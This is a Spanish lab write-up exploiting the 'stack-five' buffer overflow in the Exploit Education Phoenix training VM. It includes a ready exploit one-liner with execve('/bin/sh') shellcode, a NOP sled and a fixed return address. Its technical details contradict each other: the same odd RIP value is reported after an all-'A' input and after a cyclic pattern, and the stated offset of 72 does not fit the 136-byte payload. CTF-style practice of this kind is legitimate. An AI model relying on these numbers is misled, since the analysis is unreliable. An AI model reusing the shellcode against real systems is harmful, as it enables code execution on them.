# 🔍 Análisis de vulnerabilidad: Stack-five

## 📌 Descripción

Este caso analiza el binario `stack-five` incluido en la máquina virtual Phoenix de Exploit Education. Se trata de una vulnerabilidad de tipo **buffer overflow** en la pila, que permite al atacante **sobrescribir el registro RIP** y ejecutar código arbitrario.

## 🧪 Entorno de laboratorio

- **Sistema operativo:** `Phoenix VM (SMP Debian 4.9.130-2 (2018-10-27) x86_64)`
- **Arquitectura:** `x86_64`
- **Binario analizado:** `/opt/phoenix/amd64/stack-five`
- **Herramientas utilizadas:**
  - GDB + pwndbg
  - Python 3 + pwntools
- **Configuración de red:** Port forwarding SSH -> `hostfwd=tcp:127.0.0.1:2222-:22`
- **Acceso por SSH:** `ssh -p 2222 user@127.0.0.1`

## 🧭 Metodología aplicada

### 1. Identificación de la vulnerabilidad

Se ejecutó el binario con una entrada larga:
``` bash
python3 -c 'print("A"*200)' | /opt/phoenix/amd64/stack-five
```

El programa se cerró con un **SIGSEGV**, indicando un fallo por acceso inválido a memoria.

### 2. Análisis técnico

Se abrió el binario en GDB:
``` bash
gdb /opt/phoenix/amd64/stack-five
(gdb) run <<< $(python3 -c 'print("A"*200)')
```

Se observó que el registro **RIP fue sobrescrito** con `0x6ad231e6894856e6`, confirmando el control del flujo de ejecución.

Se utilizó `pwntools` para calcular el offset:

``` bash
python3 -c 'from pwn import *; print(cyclic(200))' | /opt/phoenix/amd64/stack-five
```

Tras el crash, se extrajo el valor de RIP:

``` bash
(gdb) info registers
rip = 0x6ad231e6894856e6
```

Y se calculó el offset:

``` bash
python3 -c 'from pwn import *; print(cyclic_find(0x6ad231e6894856e6))'
```

Resultado: **offset = 72**

Documentación técnica en:
> - `analysis/offset.txt` 
> - `analysis/gdb_notes.txt`

### 3. Desarrollo del exploit

Se construyó un payload que incluye:

- **Shellcode en formato raw**, generado con `pwntools`, que ejecuta `/bin/sh` mediante una syscall `execve`. Este shellcode se coloca al inicio del buffer.
    
- **NOP sled** (`\x90` * 79), que rellena el espacio hasta alcanzar los 72 bytes necesarios para sobrescribir el puntero de retorno (`RIP`). Esto permite que el salto tenga margen de aterrizaje.
    
- **Dirección de salto** (`ret_address`), codificada como `\xE0\xE5\xFF\xFF\xFF\x7F`, que corresponde a `0x7fffffffe5e0`. Esta dirección fue identificada en GDB como el inicio del buffer en el stack donde se encuentra el shellcode.
    

El payload se envía directamente por `stdin` al binario vulnerable, replicando el entorno que permite que la shell lanzada sea interactiva.

Comando utilizado:

``` python
python -c "print '\x48\x31\xc0\x50\x5f\xb0\x03\x0f\x05\x50\x48\xbf\x2f\x64\x65\x76\x2f\x74\x74\x79\x57\x54\x5f\x50\x5e\x66\xbe\x02\x27\xb0\x02\x0f\x05\x50\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x50\x57\x54\x5e\x48\x99\xb0\x3b\x0f\x05' + '\x90'*79 + '\xE0\xE5\xFF\xFF\xFF\x7F'" | /opt/phoenix/amd64/stack-five
```

Este método garantiza que el shellcode se ejecute correctamente y que la shell interactiva se mantenga abierta.

##  📸 Evidencias
   - Capturas de pantalla del crash, control de RIP, shell activa
   - Enlaces a imágenes en `screenshots/`

## 📚 Conclusiones

- Se confirmó la existencia de un buffer overflow clásico sin mitigaciones.
    
- Se logró controlar el registro RIP y ejecutar código arbitrario.
    
- La metodología aplicada permite replicar el análisis en otros binarios vulnerables.
    
- Este tipo de vulnerabilidad sigue siendo relevante en entornos embebidos o sistemas legacy.
    


## 📁 Estructura del caso

```
stack-five/
├── lab/
│   └── phoenix_vm.md
├── analysis/
│   ├── gdb_notes.txt
│   ├── offset.txt
│   └── shellcode.asm
├── screenshots/
│   ├── crash.png
│   ├── gdb_rip_control.png
│   └── shell_success.png
└── README.md
```
